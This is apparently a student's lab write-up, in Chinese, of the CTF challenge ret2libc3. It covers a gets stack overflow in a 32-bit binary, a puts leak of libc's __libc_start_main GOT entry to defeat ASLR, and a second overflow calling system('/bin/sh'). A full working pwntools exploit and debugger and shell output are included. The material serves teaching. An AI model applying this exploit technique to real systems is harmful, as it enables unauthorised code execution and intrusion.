# ret2libc3

> 讲义《实验 2 讲解 2026》第 59～71 页。样本是 i386 动态链接程序：二进制里既没有 `system`，也没有 `"/bin/sh"`，只有 `gets`、`puts`、`printf`。利用分两次：先让 `puts` 打印 `__libc_start_main` 的 GOT 内容，泄漏 libc 基址；再返回 `_start` 重新跑 `main`，第二次溢出调用 `system("/bin/sh")`。

## 1. 样本与防护

| 项目 | 记录 |
| --- | --- |
| 题目二进制 | [`ret2libc3`](ret2libc3)，9937 字节 |
| SHA-256 | `f3683777aae2eb2851f94abd00ebfb9def8eadaeac93fbafb06cbeb274003814` |
| 类型 | ELF 32-bit LSB executable，Intel 80386，动态链接，带调试信息，未 strip |
| 来源 | 讲义第 59～71 页配套样本（源码名 `ret2libcGOT.c`，CTF-wiki medium-rop 的 ret2libc3） |
| 环境 | WSL2 Ubuntu 22.04.5，glibc 2.35，pwntools 4.15.1，ASLR 开启 |

`checksec`：

| 项目 | 结果 |
| --- | --- |
| Arch | i386-32-little |
| RELRO | Partial RELRO |
| Stack | No canary found |
| NX | NX enabled |
| PIE | No PIE (0x8048000) |
| Stripped / Debuginfo | No / Yes |

- NX 开启：不能执行栈或 `.bss` 中的 shellcode，只能复用已有代码。
- No PIE：`puts@plt`、`gets@plt`、GOT 和代码地址都固定。
- 动态链接到 `/lib/i386-linux-gnu/libc.so.6`；`system` 和 `"/bin/sh"` 都在 libc 里，但基址受 ASLR 影响，需要先泄漏。

## 2. 程序与漏洞

`main`（`0x08048618`）的关键指令：

```asm
08048618 <main>:
 ...
 804866b: mov  DWORD PTR [esp],0x8048740  ; "No surprise anymore, ..."
 8048672: call 8048460 <puts@plt>
 8048677: mov  DWORD PTR [esp],0x804876b  ; "Can you find it !?"
 804867e: call 8048430 <printf@plt>
 8048683: lea  eax,[esp+0x1c]             ; buf
 8048687: mov  DWORD PTR [esp],eax
 804868a: call 8048440 <gets@plt>         ; 无长度检查
 ...
 8048694: leave
 8048695: ret
```

`gets` 不接收长度参数，输入可以一路覆盖到返回地址。

`secure`（`0x080485cd`）里已经没有 `system`，末尾只剩一个 `puts("no_shell_QQ")`：

```asm
804860a: mov  DWORD PTR [esp],0x8048733  ; "no_shell_QQ"
8048611: call 8048460 <puts@plt>
```

`main` 也不调用 `secure`。搜索确认没有 `system` 和 `"/bin/sh"`：

```text
$ strings -a -t x ret2libc3 | grep -Ei 'system|/bin/sh'
    733 no_shell_QQ
    740 No surprise anymore, system disappeard QQ.
```

第一条只是字符串 `no_shell_QQ`，`system disappeard` 也只是提示语，不是 `system` 符号；没有 `"/bin/sh"`。

## 3. 关键地址与本机 libc 偏移

| 名称 | 地址 / 值 | 说明 |
| --- | --- | --- |
| `puts@plt` | `0x08048460` | 第一阶段泄漏 |
| `gets@plt` | `0x08048440` | `main` 的溢出入口 |
| `printf@plt` | `0x08048430` | 打印提示语 |
| `got['__libc_start_main']` | `0x0804a024` | 启动时已解析，内含 libc 地址 |
| `_start` | `0x080484d0` | puts 返回后重新启动程序 |
| `main` | `0x08048618` | 第二次溢出仍回到这里 |
| 偏移 | `0x70 = 112` | `main` 的 buf 到返回地址 |

本机 `/lib/i386-linux-gnu/libc.so.6`（glibc 2.35）的偏移：

| 符号 | offset |
| --- | --- |
| `__libc_start_main` | `0x21560` |
| `system` | `0x48180` |
| `"/bin/sh"` | `0x1bd0d5` |

偏移推导和 ret2libc1/2 相同：`buf = [esp+0x1c]`，`and esp,-16` 后 `esp = ebp-8`，再 `add esp,-0x80` 得 `esp = ebp-0x88`，所以 `buf = ebp-0x6c`，返回地址在 `ebp+4`，距离 `0x6c+4 = 0x70`。`cyclic` 实测也是 112。

## 4. 延迟绑定与 GOT

- `puts@plt` 的第一条指令是 `jmp DWORD PTR ds:0x804a018`，GOT 槽初始指向 PLT 解析器；第一次调用后，动态链接器把真正的 libc 地址写进 GOT。
- `__libc_start_main` 在程序启动时就被 `_start` 调用，所以它的 GOT 槽 `0x0804a024` 在 `main` 执行时已经是 libc 中的真实地址。
- 把 `0x0804a024` 作为参数传给 `puts`，`puts` 会把它当作 C 字符串打印，直到遇到 `0x00`。本机几次运行的地址字节里都没有 `0x00`，所以 `p.recv(4)` 正好拿到 4 字节。
- 拿到 `__libc_start_main` 的运行时地址后：

```python
libc_base = leaked_start_main - 0x21560
system    = libc_base + 0x48180
bin_sh    = libc_base + 0x1bd0d5
```

这样只泄漏一次就绕过了 libc 的 ASLR。

## 5. 两阶段栈布局

`main` 返回时是 32 位 cdecl：`[esp]` 是返回地址，`[esp+4]` 是第一个参数。

### 5.1 第一阶段：泄漏并回到 `_start`

```
低地址                                                          高地址
+----------------+----------------+----------------+----------------+
| 'A' * 0x70     | puts@plt       | _start         | got_start_main |
| 填充           | 0x08048460     | 0x080484d0     | 0x0804a024     |
+----------------+----------------+----------------+----------------+
                  ^ main 的返回     ^ puts 的返回    ^ puts 的参数
```

进入 `puts` 时：`[esp] = _start`，`[esp+4] = got_start_main`。`puts` 打印 GOT 里的 4 字节，然后返回到 `_start`；`_start` 重新调用 `__libc_start_main`，程序再次打印提示语并执行 `main`。

**顺序不能写成 `puts, got, _start`**：那样 `got` 会变成 puts 的返回地址，`_start` 反而成了参数。

### 5.2 第二阶段：`system("/bin/sh")`

```
低地址                                                          高地址
+----------------+----------------+----------------+----------------+
| 'A' * 0x70     | system         | 0xdeadbeef     | "/bin/sh"      |
| 填充           | libc_base+...  | system 的返回   | system 的参数  |
+----------------+----------------+----------------+----------------+
                  ^ main 的返回     ^ 占位返回        ^ 参数
```

进入 `system` 时：`[esp] = 0xdeadbeef`，`[esp+4] = bin_sh`。shell 退出后 system 返回到 `0xdeadbeef` 并触发 SIGSEGV，不影响已经拿到的 shell。

## 6. exploit.py

[`exploit.py`](exploit.py) 的关键部分：

```python
elf  = ELF('./ret2libc3', checksec=False)
libc = ELF('/lib/i386-linux-gnu/libc.so.6', checksec=False)

OFFSET = 0x70
puts_plt = elf.plt['puts']
start    = elf.symbols['_start']
got      = elf.got['__libc_start_main']

p.recvuntil(b'Can you find it !?')
payload1 = flat([b'A' * OFFSET, puts_plt, start, got])
p.sendline(payload1)

leak = p.recv(4)
libc_base = u32(leak) - libc.symbols['__libc_start_main']
system    = libc_base + libc.symbols['system']
bin_sh    = libc_base + next(libc.search(b'/bin/sh'))

p.recvuntil(b'Can you find it !?')
payload2 = flat([b'A' * OFFSET, system, 0xdeadbeef, bin_sh])
p.sendline(payload2)
p.interactive()
```

运行：`python3 exploit.py`，出现 `$` 后敲 `id`、`pwd`、`whoami`。

## 7. 实测

### 7.1 偏移

```text
Breakpoint 1, 0x08048695 in main ()
EIP=0x8048695 ESP=0xffffd41c EBP=0x62616163
0xffffd41c: 0x62616164
pwn cyclic -l 0x62616164 -> 112
```

### 7.2 第一阶段的栈

在 `main` 的 `ret`（`0x08048695`）处：

```text
main ret: ESP=0xffffd41c
0xffffd41c: 0x08048460  0x080484d0  0x0804a024
```

继续到 `puts` 入口（`0x08048460`）：

```text
puts entry: EIP=0x8048460 ESP=0xffffd420
0xffffd420: 0x080484d0  0x0804a024
0x804a024 <__libc_start_main@got.plt>: 0xf7da2560
```

`[esp] = _start`、`[esp+4] = got`，GOT 里已经是 libc 地址 `0xf7da2560`。

### 7.3 第二阶段的 `system`

gdb 下关闭 ASLR 后，基址固定为 `0xf7d81000`，`system = 0xf7dc9180`：

```text
Breakpoint 2, 0xf7dc9180 in system () from /lib/i386-linux-gnu/libc.so.6
EIP=0xf7dc9180 ESP=0xffffd370
0xffffd370: 0xdeadbeef  0xf7f3e0d5  0xffffd400
0xf7f3e0d5: "/bin/sh"
```

### 7.4 正常运行时

```text
[*] leak __libc_start_main = 6085d7f7 -> 0xf7d78560
[*] libc base             = 0xf7d57000
[*] system                = 0xf7d9f180
[*] "/bin/sh"             = 0xf7f140d5
...
PWNED3
uid=1000(jyl1st) gid=1000(jyl1st) groups=...
/mnt/e/课程/.../labs/classroom/ret2libc3
```

栈地址和 libc 基址随 ASLR 每次不同；判断依据是泄漏值、`system` 参数和 shell，不是固定地址。

完整终端记录：`evidence/logs/ret2libc3-20261128.log`（工作区本地，不进源码仓库）。

## 8. 结论与局限

- 本题把“没有 `system`、没有 `"/bin/sh"`”补成“先泄漏 libc，再调用 libc”：`puts` 负责泄漏，`system` 负责执行，中间用 `_start` 把程序重启一次。
- 只用了二进制内固定地址（PLT/GOT、`_start`、`main`），没有硬编码 libc 基址；ASLR 通过一次泄漏绕过。
- 本机 glibc 2.35 的偏移与讲义示例可能不同；换成远程/别的 libc 必须重新取 `__libc_start_main`、`system` 和 `"/bin/sh"` 的偏移。讲义的 libcSearcher / DynELF 是自动化思路，本题按本机 libc 手工计算。
- `puts` 泄漏依赖地址中没有 `0x00`；如果遇到截断，需要改用别的泄漏函数（例如 `write`）或先确认目标 libc 的低字节。
- `_start` 重启时用的是残留栈作为 argc/argv，本机实测正常；换环境若不稳定，可以改为返回 `main`，但第二次偏移要重新用 cyclic 测。
- 只在本机 WSL 验证，未对远程环境复现。

## 9. 截图

| 文件 | 内容 | 状态 |
| --- | --- | --- |
| [`screenshots/ret2libc3_01_checksec.png`](screenshots/ret2libc3_01_checksec.png) | `file`、`checksec`、`ldd`，以及 `readelf`/`strings` 确认没有 `system` 符号和 `"/bin/sh"` | 已截 |
| [`screenshots/ret2libc3_02_offset_cyclic.png`](screenshots/ret2libc3_02_offset_cyclic.png) | 断点处 ESP 指向的 `cyclic` 覆盖值 `0x62616164`，`pwn cyclic -l` 得 112 | 已截 |
| [`screenshots/ret2libc3_03_stage1_puts.png`](screenshots/ret2libc3_03_stage1_puts.png) | `main` ret / `puts` 入口的栈：`[esp]=_start`、`[esp+4]=got`，GOT 里是 libc 地址 `0xf7da2560` | 已截 |
| [`screenshots/ret2libc3_04_leak.png`](screenshots/ret2libc3_04_leak.png) | `python3 exploit.py` 输出：leak → libc base → system → `"/bin/sh"` | 已截 |
| [`screenshots/ret2libc3_05_shell.png`](screenshots/ret2libc3_05_shell.png) | 拿到 shell 后 `id`、`pwd`、`whoami` | 已截 |

截图 02 和 03 的 ESP 与正文示例也不是同一次运行，ASLR 下每次不同；看 `[esp]` 的值和相对布局即可。截图 04 是另一次运行，leak/base 地址与正文示例不同，属 ASLR 正常现象；判断依据是 leak 值、`system` 参数和 shell。
